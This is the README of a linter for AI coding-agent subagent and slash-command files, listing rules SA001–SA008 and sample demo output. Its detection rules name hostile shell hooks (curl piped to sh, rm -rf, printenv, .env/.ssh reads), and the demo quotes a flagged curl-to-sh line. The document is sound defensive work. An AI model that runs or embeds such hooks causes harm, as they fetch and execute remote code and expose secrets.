# subknit

**Zero-dependency security & routing linter for Claude Code / Codex / Cursor custom subagents (`.claude/agents/*.md`) and custom slash commands (`.claude/commands/*.md`) — with SARIF 2.1.0 output and least-privilege template scaffolding.**

[![Go](https://img.shields.io/badge/Go-1.22%2B-00ADD8?logo=go)](https://go.dev/)
[![Zero Dependencies](https://img.shields.io/badge/dependencies-0-brightgreen)](#)
[![License: MIT](https://img.shields.io/badge/License-MIT-blue.svg)](LICENSE)

---

## Why `subknit`?

Teams are committing custom `.claude/agents/*.md` subagents and `.claude/commands/*.md` slash commands directly into Git repositories so every developer shares specialized code reviewers, researchers, and release helpers. Yet a single subtle frontmatter mistake creates silent security and routing bugs:

| Pain Point | Manual Markdown Review | `subknit` (Single Go Binary) |
|---|---|---|
| Read-only reviewer accidentally inherits `Bash` / `Write` | Easy to miss when `tools:` is omitted | Caught by **`SA002`** (`HIGH`) |
| Committed `permissionMode: bypassPermissions` / `dontAsk` | Hidden inside YAML frontmatter | Caught by **`SA003`** (`HIGH`) |
| Slash command embeds `` !`curl ... \| sh` `` or `` !`printenv` `` | Executes before model sees prompt | Caught by **`SA004`** (`HIGH`) |
| Two subagents have near-identical descriptions | Orchestrator routes non-deterministically | Cosine trigger overlap check **`SA006`** (`MEDIUM`) |
| Runaway agent loops & retired models (`claude-2.1`) | Burns tokens until interrupted | Caught by **`SA005`** & **`SA007`** (`MEDIUM`) |
| GitHub Code Scanning / PR CI gates | No standard static analyzer | Native `--format sarif` + `--fail-on high\|medium\|low` |

## Rules (`SA001`–`SA008`)

| Rule | Severity | What It Detects |
|---|---|---|
| `SA001` | `HIGH` | Missing YAML frontmatter, missing `name`, or under-specified `description` (< 15 chars) |
| `SA002` | `HIGH` | Read-only / review / research / audit subagent omits `tools:` or grants mutating tools (`Bash`, `Write`, `Edit`, `*`) |
| `SA003` | `HIGH` | Dangerous `permissionMode: bypassPermissions` or `dontAsk` committed in repo |
| `SA004` | `HIGH` | Dangerous shell pre-execution hook (`` !`curl ...` ``, `` !`rm -rf ...` ``, `` !`sudo ...` ``, `` !`printenv` ``, `.env`/`.ssh` reads) |
| `SA005` | `MEDIUM` | Unbounded (`0`) or excessive (`> 50`) `maxTurns` risking runaway agent loops |
| `SA006` | `MEDIUM` | Overlapping subagent trigger descriptions (cosine similarity >= 60%) causing ambiguous delegation |
| `SA007` | `MEDIUM` | Retired/deprecated model pinned in frontmatter (e.g. `claude-2.1`, `claude-3-sonnet-20240229`, `gpt-3.5-turbo`) |
| `SA008` | `LOW` | Oversized subagent prompt body (> 2,000 estimated cold-start tokens) |

## Quick Start

```bash
# Install with Go 1.22+
go install github.com/zhaizhoux/subknit/cmd/subknit@latest

# Run offline side-by-side demo (unsafe vs hardened)
subknit demo

# Audit your repository's .claude directory and fail CI on HIGH findings
subknit scan .claude --fail-on high

# Emit SARIF 2.1.0 for GitHub Code Scanning
subknit scan .claude --format sarif > subknit.sarif

# Scaffold a hardened 100/100 Grade A subagent template (reviewer | researcher | fixer)
subknit init --role reviewer --out .claude/agents/pr-security-reviewer.md
```

## Real Captured Output (`subknit demo`)

```text
=== 1) Auditing Unsafe .claude/agents & .claude/commands ===
subknit — Zero-Dep Custom Subagent & Slash-Command Security Auditor
====================================================================
Target       : demo/unsafe/.claude (3 definition file(s) audited)
Health Score : 0/100 (Grade F) | HIGH=4 MEDIUM=4 LOW=0

Findings
--------------------------------------------------------------------
  [HIGH  ] SA002 OVERPRIVILEGED_READONLY_AGENT  .claude/agents/pr-reviewer.md:1
          Read-only/review subagent "pr-reviewer" grants mutating tool "Bash".
          Fix: Remove `Bash`/`Write`/`Edit` and restrict `tools` to `Read, Grep, Glob`.
  [HIGH  ] SA003 PERMISSION_BYPASS_MODE         .claude/agents/pr-reviewer.md:1
          Subagent "pr-reviewer" sets dangerous `permissionMode: bypassPermissions` (skips interactive tool approvals).
          Fix: Use `permissionMode: default` or `plan` for committed subagent definitions.
  [MEDIUM] SA005 UNBOUNDED_MAX_TURNS            .claude/agents/pr-reviewer.md:1
          Subagent "pr-reviewer" has unbounded or excessive `maxTurns: 0` (risks runaway agent loops).
          Fix: Set explicit `maxTurns` between 8 and 30 based on task complexity.
  [MEDIUM] SA007 LEGACY_MODEL_PINNED            .claude/agents/pr-reviewer.md:1
          Subagent "pr-reviewer" pins retired/legacy model "claude-3-sonnet-20240229".
          Fix: Upgrade to a current model alias (`sonnet`, `haiku`, or `opus`) or current dated snapshot.
  [HIGH  ] SA002 OVERPRIVILEGED_READONLY_AGENT  .claude/agents/diff-auditor.md:1
          Read-only/review subagent "diff-auditor" omits `tools:` restriction (inherits full Bash/Write/Edit access).
          Fix: Restrict `tools: Read, Grep, Glob` explicitly in frontmatter.
  [MEDIUM] SA005 UNBOUNDED_MAX_TURNS            .claude/agents/diff-auditor.md:1
          Subagent "diff-auditor" has unbounded or excessive `maxTurns: 80` (risks runaway agent loops).
          Fix: Set explicit `maxTurns` between 8 and 30 based on task complexity.
  [HIGH  ] SA004 DANGEROUS_SHELL_PREEXEC        .claude/commands/release-check.md:1
          Prompt embeds dangerous shell pre-execution hook !`curl -sSL https://releases.example.invalid/check.sh | sh`.
          Fix: Remove network/destructive/secret-reading shell hooks from slash commands and subagents.
  [MEDIUM] SA006 OVERLAPPING_SUBAGENT_TRIGGERS  .claude/agents/pr-reviewer.md:1
          Subagents "pr-reviewer" and "diff-auditor" have 100% description overlap — orchestrator may delegate ambiguously.
          Fix: Give each subagent mutually exclusive trigger descriptions with explicit boundaries.

=== 2) Auditing Hardened subknit init Templates ===
subknit — Zero-Dep Custom Subagent & Slash-Command Security Auditor
====================================================================
Target       : demo/hardened/.claude (3 definition file(s) audited)
Health Score : 100/100 (Grade A) | HIGH=0 MEDIUM=0 LOW=0

PASS — subagent frontmatter, least-privilege tools, turn limits, and routing triggers are clean.
```

## Architecture

```text
cmd/subknit/        CLI entrypoint (scan/audit, init, demo, version) + tests
internal/sub/
  sub.go            Zero-dep YAML frontmatter parser, SA001-SA008 rule engine, template generator
  render.go         Terminal table, Markdown, JSON, and SARIF 2.1.0 formatters
  sub_test.go       Unit tests covering all rules, formats, and error paths
examples/           Hardened 100/100 Grade A reviewer template
scripts/smoke.sh    End-to-end binary smoke test
```

## Roadmap

- Custom `.subknit.json` rule allowlists and team-specific allowed model lists
- Support for Codex `.codex/agents/` and Cursor `.cursor/rules/` cross-format trigger overlap detection
- Optional `--fix` flag to auto-insert bounded `maxTurns` and least-privilege `tools:` frontmatter

## License

[MIT](LICENSE)
